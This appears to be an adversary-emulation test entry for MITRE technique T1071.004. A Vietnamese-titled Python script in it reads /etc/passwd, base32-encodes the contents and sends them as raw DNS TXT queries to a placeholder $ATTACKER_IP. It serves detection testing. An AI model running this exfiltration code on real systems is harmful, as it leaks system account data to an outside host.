# id: T1071.004-dns-tunnel
# attack: T1071.004
# tactic: command-and-control
# name: Giả lập DNS tunnel (40 truy vấn TXT nhãn dài, mã hoá base32) tới máy attacker
# executor: victim-user
python3 - "$ATTACKER_IP" <<'PY'
import base64, socket, struct, sys
dst = sys.argv[1]
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
data = open('/etc/passwd','rb').read()
for i in range(40):
    chunk = base64.b32encode(data[i*30:(i+1)*30] or b'x').decode().rstrip('=').lower()
    labels = [chunk[j:j+60] for j in range(0, len(chunk), 60)] + ['t%d' % i, 'exfil-lab', 'com']
    q = struct.pack('>HHHHHH', i, 0x0100, 1, 0, 0, 0) + b''.join(bytes([len(l)]) + l.encode() for l in labels) + b'\x00' + struct.pack('>HH', 16, 1)
    s.sendto(q, (dst, 53))
PY
